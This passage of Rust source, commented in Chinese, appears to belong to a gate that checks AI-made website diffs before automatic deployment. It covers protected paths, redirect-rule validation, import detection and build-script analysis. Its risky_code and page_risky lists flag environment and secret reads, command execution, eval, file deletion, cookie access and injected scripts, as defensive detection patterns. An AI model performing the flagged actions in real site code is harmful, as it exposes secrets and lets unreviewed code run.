    let segs: Vec<&str> = p.split('/').collect();
    if backend_template_or_test(p) {
        return false;
    }
    matches!(
        name,
        "package.json" | "package-lock.json" | "pnpm-lock.yaml" | "yarn.lock" | "bun.lock" | "bun.lockb" | "wrangler.toml" | "wrangler.json"
            | "wrangler.jsonc" | "pilot.json" | ".env" | ".dev.vars" | "_headers" | "_worker.js" | "tsconfig.json" | "middleware.ts" | "middleware.js"
    ) || name.starts_with(".env")
        || name.starts_with("astro.config")
        || name.starts_with("vite.config")
        || name.starts_with("next.config")
        || name.starts_with("svelte.config")
        || name.starts_with("tailwind.config")
        // 其它框架的构建入口和配置、托管平台的重定向配置：构建时在本机执行，或直接改线上路由
        || ["nuxt.config", "gatsby-", "remix.config", "rollup.config", "webpack.config", "postcss.config", "babel.config", "eleventy.config", ".eleventy", "build.", "prebuild.", "postbuild."].iter().any(|p| name.starts_with(p))
        || matches!(name, "vercel.json" | "netlify.toml" | "firebase.json" | "now.json")
        || matches!(first, ".github" | "worker" | "workers" | "functions" | "server" | "scripts" | "node_modules" | "cmd" | "internal" | "deploy" | "bin" | "migrations")
        || segs.iter().any(|s| matches!(*s, "api" | "server" | "functions" | "middleware"))
        || matches!(name, "go.mod" | "go.sum" | "Makefile" | "Dockerfile")
        || ["py", "sh", "rs", "go", "toml", "yml", "yaml", "sql"].iter().any(|e| name.ends_with(&format!(".{e}")))
}

/// Go / Python 站点放在 internal/、cmd/、server/ 里的页面模板（.html / .tmpl / .gohtml）、正文（.md / .mdx）和测试文件（_test.go、test_*.py）：
/// 模板和正文是页面内容，测试只在上线前的检查里跑、不会上线，都不算服务端代码。
/// 脚本、CI、部署、Worker / Functions / middleware 目录里的照样拦（Functions 目录里每个文件都可能变成线上路由）。
fn backend_template_or_test(p: &str) -> bool {
    let name = p.rsplit('/').next().unwrap_or(p);
    let first = p.split('/').next().unwrap_or("");
    if matches!(first, ".github" | "node_modules" | "deploy" | "migrations" | "scripts" | "bin" | "worker" | "workers" | "functions")
        || p.split('/').any(|s| matches!(s, "functions" | "middleware"))
    {
        return false;
    }
    template_page(name) || test_file(name)
}

/// 后端渲染的页面模板和正文文件
fn template_page(name: &str) -> bool {
    ["html", "htm", "tmpl", "gohtml", "md", "mdx", "markdown"].iter().any(|e| name.ends_with(&format!(".{e}")))
}

/// 测试文件：按方案的「拦截等级」判断，新加的代码照样查危险写法。
fn test_file(name: &str) -> bool {
    name.ends_with("_test.go") || (name.ends_with(".py") && (name.starts_with("test_") || name.ends_with("_test.py")))
}

/// 测试代码（任何语言）：只在检查里跑、访客看不到，里面的文字不是页面正文，不送内容质检、不算字数。
/// excxf 的 server_test.go 写了六种语言的期望标题，被当成正文判成「空话多、像写给编辑的话」，还交回 AI 重写了一次
fn test_source(f: &str) -> bool {
    let name = f.rsplit('/').next().unwrap_or(f);
    test_file(name) || name.contains(".test.") || name.contains(".spec.") || f.split('/').rev().skip(1).any(|d| matches!(d, "__tests__" | "tests" | "test" | "testdata"))
}

/// 放进站点「算网站内容的代码文件」清单也不放行的：依赖、锁文件、构建 / 部署 / CI 配置、密钥配置、
/// 数据库迁移、脚本。剩下被 `hard_forbidden` 拦的（比如 Go 站把页面写在 internal/site/build.go 里）可以按站点放行。
pub fn never_allow(path: &str) -> bool {
    let p = path.trim_start_matches("./");
    let name = p.rsplit('/').next().unwrap_or(p);
    let first = p.split('/').next().unwrap_or("");
    hard_forbidden(p)
        && (matches!(
            name,
            "package.json" | "package-lock.json" | "pnpm-lock.yaml" | "yarn.lock" | "bun.lock" | "bun.lockb" | "wrangler.toml" | "wrangler.json" | "wrangler.jsonc" | "pilot.json" | ".env" | ".dev.vars" | "_headers" | "_worker.js" | "tsconfig.json"
                | "go.mod" | "go.sum" | "Makefile" | "Dockerfile" | "Cargo.toml" | "Cargo.lock" | "requirements.txt" | "pyproject.toml"
        ) || name.starts_with(".env")
            || ["astro.config", "vite.config", "next.config", "svelte.config", "tailwind.config"].iter().any(|x| name.starts_with(x))
            || matches!(first, ".github" | "node_modules" | "deploy" | "migrations" | "scripts" | "bin")
            || ["sh", "toml", "yml", "yaml", "sql"].iter().any(|e| name.ends_with(&format!(".{e}"))))
}

// ---------------------------------------------------------------------------
// 托管平台的跳转文件（Cloudflare Pages / Netlify 的 _redirects）：按每条规则的内容判，不按文件名一刀切。
// 运营任务本来就会让 AI 给旧地址加 301（旧站网址、合并弱页），以前一律留给人确认，等于这类任务永远自动不了。
// ---------------------------------------------------------------------------

/// `_redirects` 里的一条规则
#[derive(Clone, Debug, PartialEq)]
pub struct Redirect {
    pub from: String,
    pub to: String,
    pub status: u16,
}

pub fn redirect_file(path: &str) -> bool {
    path.rsplit('/').next() == Some("_redirects")
}

fn short(l: &str) -> String {
    l.trim().chars().take(60).collect()
}

/// 一行规则：`来源 目标 [状态码]`，空行和注释返回 Ok(None)。能自动上线的只有：站内精确地址（可以带 `:lang` 这种
/// 占位段，不能带查询串）301 / 302 / 307 / 308 跳到站内路径；或者整个目录搬家 `/旧目录/* /新目录/:splat`
/// （来源只能在末尾带一个 `/*`、不带占位段，目标只能在末尾带 `:splat`；盖没盖住已有页面、新目录有没有页面，构建完对照产物查）。
/// 改写（200）、代理、跳外站、带条件参数的不行。
fn parse_redirect(line: &str) -> Result<Option<Redirect>, String> {
    let t = line.trim();
    if t.is_empty() || t.starts_with('#') {
        return Ok(None);
    }
    let parts: Vec<&str> = t.split_whitespace().collect();
    let (Some(from), Some(to)) = (parts.first(), parts.get(1)) else { return Err(format!("「{}」不是「来源 目标 状态码」的写法", short(t))) };
    if parts.len() > 3 || parts.get(2).is_some_and(|s| s.ends_with('!')) {
        return Err(format!("「{}」带了强制标记或条件参数", short(t)));
    }
    let status = match parts.get(2) {
        None => 301,
        Some(s) => s.parse::<u16>().map_err(|_| format!("「{}」的状态码不是数字", short(t)))?,
    };
    if !matches!(status, 301 | 302 | 307 | 308) {
        return Err(format!("「{}」不是跳转（{status} 是改写 / 代理，会把别的内容当成这个地址）", short(t)));
    }
    let dir = from.strip_suffix("/*").filter(|d| !d.contains('*') && !d.contains(':'));
    if !from.starts_with('/') || (from.contains('*') && dir.is_none()) || from.contains('?') {
        return Err(format!("「{}」的来源不是站内的精确地址", short(t)));
    }
    let splat = to.strip_suffix(":splat").is_some_and(|d| d.ends_with('/') && !d.contains(':'));
    if !to.starts_with('/') || to.starts_with("//") || to.contains("://") || to.contains('*') || (to.contains(":splat") && !(splat && dir.is_some())) {
        return Err(format!("「{}」的目标不是站内路径", short(t)));
    }
    Ok(Some(Redirect { from: from.to_string(), to: to.to_string(), status }))
}

/// 这次差异里 `_redirects` 的改动：只许新加规则（删掉或改了已有的规则，老地址就会失效）。
/// 返回新加的规则；不能自动上线时返回原因。
fn redirect_rules(f: &FileDiff) -> Result<Vec<Redirect>, String> {
    if f.deleted {
        return Err("删掉了跳转文件".into());
    }
    if let Some(l) = f.removed.iter().find(|l| parse_redirect(l) != Ok(None)) {
        return Err(format!("删掉或改了已有的跳转规则「{}」", short(l)));
    }
    let mut out = Vec::new();
    for l in &f.added {
        if let Some(r) = parse_redirect(l)? {
            out.push(r);
        }
    }
    Ok(out)
}

/// 整份差异里新加的跳转规则（`redirect_rules` 没通过的文件跳过，它们已经在判定里拦下了）
pub fn redirects_added(diff: &str) -> Vec<Redirect> {
    split_diff(diff).iter().filter(|f| redirect_file(&f.file)).filter_map(|f| redirect_rules(f).ok()).flatten().collect()
}

/// 把构建产物里的文件路径（`a/index.html`、`b.html`、`c.png`）和网址路径统一成比较用的形式：去掉 index.html 和末尾的 /
fn url_key(p: &str) -> String {
    let p = p.split(['?', '#']).next().unwrap_or("").trim_start_matches('/');
    let p = p.strip_suffix("index.html").unwrap_or(p).trim_end_matches('/');
    format!("/{p}")
}

/// `/:lang/kyc.html` 这种带占位段的来源和一个具体路径对不对得上（`.html` 结尾的文件不带后缀也能打开）
fn redirect_hits(from: &str, built_key: &str) -> bool {
    let seg = |p: &str| p.trim_matches('/').split('/').map(str::to_string).collect::<Vec<_>>();
    let a = seg(from);
    let fits = |b: &str| { let b = seg(b); a.len() == b.len() && a.iter().zip(&b).all(|(x, y)| x.starts_with(':') || x == y) };
    fits(built_key) || built_key.strip_suffix(".html").is_some_and(|b| fits(b))
}

/// 新加的跳转规则对照构建产物：目标得是构建出来的页面（不然跳过去就是 404），来源不能是已有页面（跳转会把它盖住）。
/// `built` 是构建产物里的文件路径。返回不能自动上线的原因。
pub fn redirect_problems(rules: &[Redirect], built: &[String]) -> Vec<String> {
    let keys: Vec<String> = built.iter().map(|b| url_key(b)).collect();
    let exists = |p: &str| { let k = url_key(p); keys.iter().any(|b| *b == k || b.strip_suffix(".html").is_some_and(|s| s == k)) };
    let mut out = Vec::new();
    for r in rules {
        // 整个目录搬家：旧目录下不能有构建出来的页面（会被盖住），新目录下要有页面
        if let Some(dir) = r.from.strip_suffix("/*") {
            let d = url_key(dir);
            let under = |k: &String| *k == d || k.starts_with(&format!("{}/", d.trim_end_matches('/')));
            if let Some(b) = keys.iter().find(|k| under(k)) {
                out.push(format!("跳转来源 {} 会盖住已有页面 {b}", r.from));
            }
            match r.to.strip_suffix(":splat") {
                Some(t) => {
                    let t = url_key(t);
                    if !keys.iter().any(|k| k.starts_with(&format!("{}/", t.trim_end_matches('/')))) {
                        out.push(format!("跳转目标目录 {t}/ 在构建产物里没有页面"));
                    }
                }
                None if !exists(&r.to) && !rules.iter().any(|o| o.from == r.to) => out.push(format!("跳转目标 {} 在构建产物里没有这个页面", r.to)),
                None => {}
            }
            continue;
        }
        if r.to.contains(':') {
            out.push(format!("跳转目标 {} 带占位符，查不了页面存不存在", r.to));
        } else if !exists(&r.to) && !rules.iter().any(|o| o.from == r.to) {
            out.push(format!("跳转目标 {} 在构建产物里没有这个页面", r.to));
        }
        if let Some(b) = keys.iter().find(|b| redirect_hits(&r.from, b)) {
            out.push(format!("跳转来源 {} 会盖住已有页面 {b}", r.from));
        }
    }
    out
}

/// 构建产物的 `_redirects` 里有规则接住这个网址路径（旧地址 301 到新页面：线上能打开，验收时按页面查）
pub fn redirected_in(out: &Path, path: &str) -> bool {
    let Ok(txt) = std::fs::read_to_string(out.join("_redirects")) else { return false };
    let p = url_key(path);
    crate::migrate_extract::parse_redirects(&txt).iter().any(|(from, _, _)| {
        redirect_hits(&url_key(from), &p) || from.strip_suffix('*').is_some_and(|pre| p.starts_with(pre.trim_end_matches('/')))
    })
}

/// 线上直接跑请求的代码：Worker、Pages Functions、中间件、API 路由。页面验收测不到它们坏没坏，
/// 「代码改动：全部」也不放行，要放就把文件加进站点的「算网站内容的代码文件」清单。
fn edge_runtime(path: &str) -> bool {
    let p = path.trim_start_matches("./");
    let name = p.rsplit('/').next().unwrap_or(p);
    let first = p.split('/').next().unwrap_or("");
    matches!(first, "worker" | "workers" | "functions")
        || p.split('/').any(|s| matches!(s, "api" | "functions" | "middleware"))
        || name.starts_with("middleware.")
        || name == "_worker.js"
}

/// 文件在不在站点的「算网站内容的代码文件」清单里：写完整路径，或以 / 结尾的目录。
pub fn listed(path: &str, list: &[String]) -> bool {
    let p = path.trim_start_matches("./");
    list.iter().map(|x| x.trim().trim_start_matches("./")).filter(|x| !x.is_empty()).any(|x| if x.ends_with('/') { p.starts_with(x) } else { p == x })
}

/// 站点代码（模板、组件、样式、前端脚本）：按方案的「拦截等级」决定能不能自动上线。
fn site_code_file(path: &str) -> bool {
    let name = path.rsplit('/').next().unwrap_or(path);
    ["ts", "tsx", "js", "jsx", "mjs", "cjs", "css", "scss", "less"].iter().any(|e| name.ends_with(&format!(".{e}")))
}

/// 模板类文件（.astro / .vue / .svelte）里写着代码，和代码文件一样查危险写法。
fn template_file(path: &str) -> bool {
    ["astro", "vue", "svelte", "jsx", "tsx"].iter().any(|e| path.ends_with(&format!(".{e}")))
}

/// 一行 import 引入的外部包名（`next/link` → `next`，`@scope/pkg/x` → `@scope/pkg`）。本地文件、路径别名、
/// astro 虚拟模块、只引类型的 `import type` 返回 None。
pub fn import_package(line: &str) -> Option<String> {
    let t = line.trim();
    if t.starts_with("import type ") {
        return None;
    }
    let spec = t.strip_prefix("import ").and_then(|r| r.rsplit_once(" from ").map(|x| x.1)).or_else(|| t.strip_prefix("import ").filter(|r| r.starts_with('\'') || r.starts_with('"')))?;
    let spec = spec.trim().trim_end_matches(';').trim_matches(['\'', '"']);
    let local = spec.starts_with('.') || spec.starts_with('/') || spec.starts_with("~/") || spec.starts_with("@/") || spec.starts_with("$lib") || spec.starts_with("astro:") || spec.starts_with("astro/") || spec == "astro";
    if local || spec.is_empty() {
        return None;
    }
    // Node 自带模块 `node:fs` 和 `fs` 是同一个
    let spec = spec.strip_prefix("node:").unwrap_or(spec);
    let mut parts = spec.split('/');
    let first = parts.next()?;
    Some(if first.starts_with('@') { format!("{first}/{}", parts.next().unwrap_or_default()) } else { first.to_string() })
}

/// 站点代码里本来就在 import 的包（`git grep` 出来的 import 行）：Node 自带模块（`node:fs`）不在 package.json 里，
/// 站点已经在用就不算新引入
pub fn imported_packages(lines: &str) -> Vec<String> {
    let mut out: Vec<String> = lines.lines().filter_map(import_package).collect();
    out.sort();
    out.dedup();
    out
}

/// 站点 package.json 里声明的依赖包名（dependencies / devDependencies）。
pub fn declared_deps(app_dir: &Path) -> Vec<String> {
    let Ok(raw) = std::fs::read_to_string(app_dir.join("package.json")) else { return Vec::new() };
    let Ok(pkg) = serde_json::from_str::<serde_json::Value>(&raw) else { return Vec::new() };
    ["dependencies", "devDependencies"].iter().filter_map(|k| pkg[*k].as_object()).flat_map(|o| o.keys().cloned()).collect()
}

/// 新加的代码里不该自动上线的写法：读环境变量 / 密钥、调外部服务、执行命令、动态执行、引入新的外部包。
/// 这一行里有没有不是「写死的本地相对路径」的动态 import：拼出来的、变量、包名、node: 模块、网址都算
fn foreign_dynamic_import(t: &str) -> bool {
    t.match_indices("import(").any(|(i, _)| {
        let rest = t[i + "import(".len()..].trim_start();
        let Some(q) = rest.chars().next().filter(|c| matches!(c, '"' | '\'' | '`')) else { return true };
        let body = &rest[1..];
        let Some(end) = body.find(q) else { return true };
        let spec = &body[..end];
        let local = (spec.starts_with("./") || spec.starts_with("../")) && !spec.contains("${");
        !(local && body[end + 1..].trim_start().starts_with(')'))
    })
}

pub fn risky_code(line: &str) -> Option<&'static str> {
    let t = line.trim();
    if t.starts_with("//") || t.starts_with('*') || t.starts_with("/*") {
        return None;
    }
    for (pat, why) in [
        ("process.env", "读环境变量"),
        ("import.meta.env", "读环境变量"),
        ("Astro.locals.runtime", "读运行环境（密钥、数据库）"),
        ("child_process", "执行命令"),
        ("eval(", "动态执行代码"),
        ("new Function(", "动态执行代码"),
        ("fetch(", "请求外部服务"),
        ("XMLHttpRequest", "请求外部服务"),
        ("document.cookie", "读写 cookie"),
        ("dangerouslySetInnerHTML", "直接插入 HTML"),
        ("set:html", "直接插入 HTML"),
        ("<script src=\"http", "引入外部脚本"),
        // Go / Python 站点的页面代码（按站点放行的文件）
        ("os.Getenv", "读环境变量"),
        ("os.LookupEnv", "读环境变量"),
        ("os.environ", "读环境变量"),
        ("exec.Command", "执行命令"),
        ("\"os/exec\"", "执行命令"),
        ("subprocess", "执行命令"),
        ("http.Get(", "请求外部服务"),
        ("http.Post(", "请求外部服务"),
        ("http.NewRequest", "请求外部服务"),
        ("requests.get(", "请求外部服务"),
        ("requests.post(", "请求外部服务"),
        ("http.Client", "请求外部服务"),
        ("urllib.request", "请求外部服务"),
        ("urlopen(", "请求外部服务"),
        ("os.Remove", "删除文件"),
        ("import(", "动态加载代码"),
        ("__import__", "动态执行代码"),
        ("globalThis[", "动态执行代码"),
        ("process[", "动态执行代码"),
        ("Reflect.", "动态执行代码"),
        ("os.system(", "执行命令"),
        ("os.popen(", "执行命令"),
        ("shutil.rmtree", "删除文件"),
    ] {
        // 动态 import 一个写死的本仓库相对路径（测试里 `await import("../src/lib/calculators.js")`）：和普通 import 本地文件一样
        if pat == "import(" && !foreign_dynamic_import(t) {
            continue;
        }
        if t.contains(pat) {
            return Some(why);
        }
    }
    // 新引入的外部包（不是本地文件 / 路径别名 / astro: 虚拟模块）；只引类型的 `import type` 编译后就没了，不算
    if import_package(t).is_some() {
        return Some("引入了外部包");
    }
    if t.contains("require(") {
        return Some("引入了外部包");
    }
    None
}

/// 页面文件（Markdown / HTML / SVG）里不该自动上线的写法：Markdown 允许内嵌 HTML，Astro 原样渲染，`public/` 下的 HTML / SVG 直接上线。
/// 脚本、事件处理、javascript: 任何等级都要人看；iframe / object / embed 按「直接插入 HTML」算（方案可以放行）。
/// `markdown`：正文文件（.md / .mdx）里任何 <script> 都硬拦；模板（.astro / .html / .svg）里内联 <script> 是正常写法，
/// 只硬拦引外站脚本和 javascript:，其余按「直接插入 HTML」（方案可以放行）
fn page_risky(line: &str, markdown: bool) -> Option<&'static str> {
    let l = line.to_ascii_lowercase();
    // 结构化数据（<script type="application/ld+json">…）不是可执行脚本，页面模板里改它是常见任务
    let ld_json = l.contains("<script") && l.contains("application/ld+json") && !l.contains("src=");
    let external = l.contains("<script") && l.contains("src=") && (l.contains("src=\"http") || l.contains("src='http") || l.contains("src=\"//") || l.contains("src='//"));
    // javascript: 要在属性值的位置（前面是 = 或引号），正文里的「JavaScript: 基础」不算
    let js_url = l.match_indices("javascript:").any(|(i, _)| l[..i].trim_end().ends_with(['=', '"', '\'', '(']));
    if external || js_url || (markdown && l.contains("<script") && !ld_json) {
        return Some("插入脚本");
    }
    // 标签属性里的事件处理：onclick= / onload= / onerror=（前面是空格或引号、处在标签里，后面紧跟 =）
    let mut from = 0;
    while let Some(i) = l[from..].find("on") {
        let i = from + i;
        let before_ok = i > 0 && matches!(l.as_bytes()[i - 1], b' ' | b'"' | b'\'');
        let in_tag = l[..i].rfind('<').is_some_and(|lt| l[lt..i].find('>').is_none());
        let rest = &l[i + 2..];
        let name_len = rest.chars().take_while(|c| c.is_ascii_alphabetic()).count();
        if before_ok && in_tag && name_len >= 3 && rest[name_len..].starts_with('=') {
            return Some("插入脚本");
        }
        from = i + 2;
    }
    if (l.contains("<script") && !ld_json) || l.contains("<iframe") || l.contains("<object") || l.contains("<embed") {
        return Some(if l.contains("<script") { "内联脚本" } else { "嵌入外部页面" });
    }
    None
}

/// `set:html={x}` / `dangerouslySetInnerHTML={{ __html: x }}` 里插的 x 是这次在同一个文件里新写的一段固定 HTML：
/// `const x = \`…\`;`（可以包一层翻译函数，如 udneo 的 `z(\`…\`)`）。这和把 HTML 直接写进模板一样，访客改不了它。
/// 放行要求：x 只定义一次、是字符串字面量；里面的 HTML 没有脚本、事件、iframe、javascript:；
/// 插进去的 `${y}` 只能是同一文件里新定义的常量（如 `const fees = href(locale, '/posts/x/');`），
/// 而且定义里不读请求（网址、参数、cookie）、没有别的危险写法。其余照旧按「直接插入 HTML」拦。
fn static_html_var(added: &[String], line: &str) -> bool {
    let ident = |s: &str| -> String { s.trim_start().chars().take_while(|c| c.is_alphanumeric() || *c == '_' || *c == '$').collect() };
    let after = line.find("set:html={").map(|i| &line[i + 10..]).or_else(|| line.find("__html:").map(|i| &line[i + 7..]));
    let Some(after) = after else { return false };
    let name = ident(after);
    if name.is_empty() || !after.trim_start()[name.len()..].trim_start().starts_with('}') {
        return false;
    }
    // 只认 const 定义（一行开头），定义多次的不认
    let def_of = |n: &str| -> Vec<usize> {
        added.iter().enumerate().filter(|(_, l)| l.trim_start().strip_prefix("const ").map(ident).is_some_and(|id| id == n) && l.contains('=')).map(|(i, _)| i).collect()
    };
    let defs = def_of(&name);
    let [at] = defs[..] else { return false };
    let first = &added[at];
    let mut rhs = first[first.find('=').unwrap() + 1..].trim_start();
    // 包一层函数调用：z(`…`) / t(`…`)
    let call = ident(rhs);
    if !call.is_empty() && rhs[call.len()..].starts_with('(') {
        rhs = &rhs[call.len() + 1..];
    }
    let Some(q) = rhs.chars().next().filter(|c| matches!(c, '`' | '\'' | '"')) else { return false };
    // 收集字面量正文，到结尾的引号为止；结尾后面只能是 `)`、`;`、`,`
    let mut body: Vec<&str> = Vec::new();
    let mut rest = &rhs[1..];
    let mut i = at;
    loop {
        if let Some(end) = rest.find(q) {
            if rest[..end].ends_with('\\') {
                return false;
            }
            body.push(&rest[..end]);
            if !rest[end + 1..].trim().chars().all(|c| matches!(c, ')' | ';' | ',')) {
                return false;
            }
            break;
        }
        if q != '`' {
            return false;
        }
        body.push(rest);
        i += 1;
        let Some(next) = added.get(i) else { return false };
        rest = next;
    }
    const REQUEST: &[&str] = &["Astro.url", "Astro.request", "Astro.params", "Astro.cookies", "Astro.locals", "Astro.site", "searchParams", "location", "document", "window", "await", "cookies", "headers", "query"];
    for b in &body {
        if page_risky(b, true).is_some() || risky_code(b).is_some() {
            return false;
        }
        // 插进去的只能是新定义的常量，定义里不读请求、没有危险写法
        let mut from = 0;
        while let Some(j) = b[from..].find("${") {
            let start = from + j + 2;
            let Some(len) = b[start..].find('}') else { return false };
            let id = b[start..start + len].trim();
            if id.is_empty() || ident(id) != id {
                return false;
            }
            let ds = def_of(id);
            let [d] = ds[..] else { return false };
            let dl = &added[d];
            if risky_code(dl).is_some() || REQUEST.iter().any(|r| dl.contains(r)) || !dl.trim_end().ends_with(';') {
                return false;
            }
            from = start + len;
        }
    }
    true
}

/// 危险写法对应的拦截类型：直接插入 HTML、读环境变量、引入外部包可以按方案放行；调外部服务、执行命令这些不行。
fn risky_kind(why: &str) -> &'static str {
    match why {
        "直接插入 HTML" | "嵌入外部页面" | "内联脚本" => "html",
        "读环境变量" | "读运行环境（密钥、数据库）" => "env",
        "引入了外部包" => "package",
        _ => "",
    }
}

/// 站点构建时（npm 的 prebuild / build / postbuild）跑的脚本里写到的数据文件名：这些文件每次构建都会被重写。
/// 只认 json / csv / txt / xml 这类数据，脚本、配置不算。读不到 package.json 返回空。
pub fn build_outputs(app_dir: &Path) -> Vec<String> {
    let Ok(raw) = std::fs::read_to_string(app_dir.join("package.json")) else { return Vec::new() };
    let Ok(pkg) = serde_json::from_str::<serde_json::Value>(&raw) else { return Vec::new() };
    let cmds: Vec<&str> = ["prebuild", "build", "postbuild"].iter().filter_map(|k| pkg["scripts"][*k].as_str()).collect();
    let mut out: Vec<String> = Vec::new();
    for cmd in cmds {
        for tok in cmd.split(|c: char| c.is_whitespace() || matches!(c, '&' | ';' | '|' | '"' | '\'')) {
            if !["mjs", "js", "cjs", "ts", "mts"].iter().any(|e| tok.ends_with(&format!(".{e}"))) {
                continue;
            }
            let Ok(src) = std::fs::read_to_string(app_dir.join(tok)) else { continue };
            // 只看引号里的字符串（文件路径），res.json() 这种代码不算；而且要真写了它（见 script_writes）
            for word in src.split(['"', '\'', '`']).skip(1).step_by(2) {
                let name = word.rsplit('/').next().unwrap_or(word);
                if ["json", "csv", "txt", "xml"].iter().any(|e| name.ends_with(&format!(".{e}"))) && name.len() > 5 && !matches!(name, "package.json" | "tsconfig.json" | "package-lock.json") && script_writes(&src, name) {
                    out.push(name.to_string());
                }
            }
        }
    }
    out.sort();
    out.dedup();
    out
}

/// 构建脚本真的写这个文件：写入类调用（writeFileSync、writeJson、自己定义的 save… 这类名字里带 write / save / output 的函数）
/// 的参数里有这个文件名，或者有指向它的变量（`const OUT = new URL('../src/data/withdrawal-fees.json', …)`）。
/// 只读它的不算：gategas 构建后跑的 figures.mjs 只 readFileSync('src/data/shots.json') 拿截图来源生成图说，
/// 原来只要提到就当构建产物，AI 给新截图登记的来源和尺寸被「还原构建时自动生成的数据文件」删掉两次，构建一直失败。
fn script_writes(src: &str, name: &str) -> bool {
    let quoted = |l: &str| ['"', '\'', '`'].iter().any(|q| l.split(*q).skip(1).step_by(2).any(|w| w.rsplit('/').next() == Some(name)));
    // 绑定了这个文件路径的变量名
    let mut vars: Vec<String> = Vec::new();
    for l in src.lines().filter(|l| quoted(l)) {
        let t = l.trim_start();
        for kw in ["const ", "let ", "var "] {
            if let Some(rest) = t.strip_prefix(kw) {
                let id: String = rest.chars().take_while(|c| c.is_alphanumeric() || *c == '_' || *c == '$').collect();
                if !id.is_empty() && rest[id.len()..].trim_start().starts_with('=') {
                    vars.push(id);
                }
            }
        }
    }
    let word = |hay: &str, id: &str| hay.match_indices(id).any(|(i, _)| {
        let before = hay[..i].chars().next_back();
        let after = hay[i + id.len()..].chars().next();
        !before.is_some_and(|c| c.is_alphanumeric() || c == '_' || c == '$' || c == '.') && !after.is_some_and(|c| c.is_alphanumeric() || c == '_' || c == '$')
    });
    let b = src.as_bytes();
    let mut i = 0;
    while i < b.len() {
        // 一个调用：名字 + 左括号
        if b[i] == b'(' {
            let head = &src[..i];
            let callee: String = head.chars().rev().take_while(|c| c.is_alphanumeric() || *c == '_' || *c == '$').collect::<Vec<_>>().into_iter().rev().collect();
            let low = callee.to_ascii_lowercase();
            if ["write", "save", "output"].iter().any(|w| low.contains(w)) {
                let end = (i + 300).min(src.len());
                let mut end = end;
                while !src.is_char_boundary(end) {
                    end -= 1;
                }
                let args = &src[i..end];
                // 到这个调用的右括号为止（括号配平；字符串里的括号忽略不了也无妨，只是多看几个字）
                let mut depth = 0;
                let mut stop = args.len();
                for (j, c) in args.char_indices() {
                    match c {
                        '(' => depth += 1,
                        ')' => {
                            depth -= 1;
                            if depth == 0 {
                                stop = j;
                                break;
                            }
                        }
                        _ => {}
                    }
                }
                let args = &args[..stop];
                if quoted(args) || vars.iter().any(|v| word(args, v)) {
                    return true;
                }
            }
        }
        i += 1;
    }
    false
}

/// 构建脚本提到的 JSON 就在 scripts/ 目录里：构建时会读到它，不算闲置的数据
fn script_json(mention: &str, dirs: [&Path; 2]) -> Option<String> {
    let name = mention.rsplit('/').next().filter(|n| n.len() > 5 && (n.ends_with(".json") || table_data(n)))?;
    dirs.iter().any(|d| d.ends_with("scripts") && d.join(name).is_file()).then(|| name.to_string())
}

/// Makefile 里的目标：目标名 →（依赖的目标，命令）。第一个目标是 `make` 不带参数时跑的
struct Makefile {
    first: Option<String>,
    targets: Vec<(String, Vec<String>, String)>,
}

fn read_makefile(app_dir: &Path) -> Option<Makefile> {
    let raw = ["Makefile", "makefile", "GNUmakefile"].iter().find_map(|n| std::fs::read_to_string(app_dir.join(n)).ok())?;
    let mut mk = Makefile { first: None, targets: Vec::new() };
    let mut current: Vec<usize> = Vec::new();
    for line in raw.lines() {
        if let Some(cmd) = line.strip_prefix('\t') {
            for &i in &current {
                mk.targets[i].2.push_str(cmd);
                mk.targets[i].2.push('\n');
            }
            continue;
        }
        let t = line.trim();
        if t.is_empty() || t.starts_with('#') {
            continue;
        }
        current.clear();
        // 变量赋值（X = y / X := y / X ?= y）不是目标
        let Some((names, rest)) = t.split_once(':') else { continue };
        if rest.starts_with('=') || names.contains('=') || names.ends_with(['?', '+', '!']) {
            continue;
        }
        let (deps, inline) = rest.split_once(';').unwrap_or((rest, ""));
        let deps: Vec<String> = deps.split_whitespace().map(str::to_string).collect();
        for n in names.split_whitespace().filter(|n| !n.starts_with('.')) {
            if mk.first.is_none() {
                mk.first = Some(n.to_string());
            }
            mk.targets.push((n.to_string(), deps.clone(), format!("{inline}\n")));
            current.push(mk.targets.len() - 1);
        }
    }
    Some(mk)
}

/// 构建、检查、部署会跑到的脚本文件名：package.json 里 build / check / test / lint / deploy 一类命令（连同 pre / post 和
/// 它们 npm run 到的命令）、站点设置里的构建、检查、部署命令点到的脚本（`make x` 按 Makefile 展开），
/// 这些脚本 import / 提到的本地脚本，以及读到的 scripts/ 下的 JSON。
/// 没有 package.json 的站（Go / Python）只按站点命令和 Makefile 查；package.json 写坏了、命令里 `make` 的目标在 Makefile 里找不到，返回 None（scripts/ 下一律拦）
pub fn build_scripts(app_dir: &Path, commands: &[String]) -> Option<Vec<String>> {
    let scripts = match std::fs::read_to_string(app_dir.join("package.json")) {
        Ok(raw) => serde_json::from_str::<serde_json::Value>(&raw).ok()?["scripts"].as_object().cloned().unwrap_or_default(),
        Err(_) => Default::default(),
    };
    let makefile = read_makefile(app_dir);
    let ext = |t: &str| ["mjs", "js", "cjs", "ts", "mts", "py", "sh", "bash"].iter().any(|e| t.ends_with(&format!(".{e}")));
    // 脚本里写成 "$root_dir/scripts/build-linux.sh" 这种拼出来的路径：按文件名认。候选是 scripts/、deploy/、bin/ 和根目录下的脚本
    let candidates: Vec<String> = ["", "scripts", "deploy", "bin"]
        .iter()
        .filter_map(|d| std::fs::read_dir(app_dir.join(d)).ok().map(|r| (d, r)))
        .flat_map(|(d, r)| r.flatten().filter_map(move |e| e.file_name().to_str().map(|n| if d.is_empty() { n.to_string() } else { format!("{d}/{n}") })))
        .filter(|f| ext(f) && f.rsplit('/').next().is_some_and(|n| n.len() > 4))
        .collect();
    let mut todo: Vec<String> = commands.to_vec();
    for k in ["prebuild", "build", "postbuild", "precheck", "check", "postcheck", "test", "lint", "predeploy", "deploy", "postdeploy"] {
        if let Some(v) = scripts.get(k).and_then(|v| v.as_str()) {
            todo.push(v.to_string());
        }
    }
    let scripts_dir = app_dir.join("scripts");
    let mut read_json: Vec<String> = Vec::new();
    let (mut seen_cmd, mut files): (Vec<String>, Vec<String>) = (Vec::new(), Vec::new());
    let mut i = 0;
    loop {
    while let Some(cmd) = todo.pop() {
        if seen_cmd.contains(&cmd) || seen_cmd.len() > 100 {
            continue;
        }
        seen_cmd.push(cmd.clone());
        // 按 && ; | 换行分成一条条命令，`make a b` 的目标只取同一条命令里的
        for part in cmd.split(['&', ';', '|', '\n']) {
        let toks: Vec<&str> = part.split(|c: char| c.is_whitespace() || matches!(c, '"' | '\'')).filter(|t| !t.is_empty()).collect();
        for (i, t) in toks.iter().enumerate() {
            if *t == "run" && i > 0 && matches!(toks[i - 1], "npm" | "pnpm" | "yarn" | "bun") {
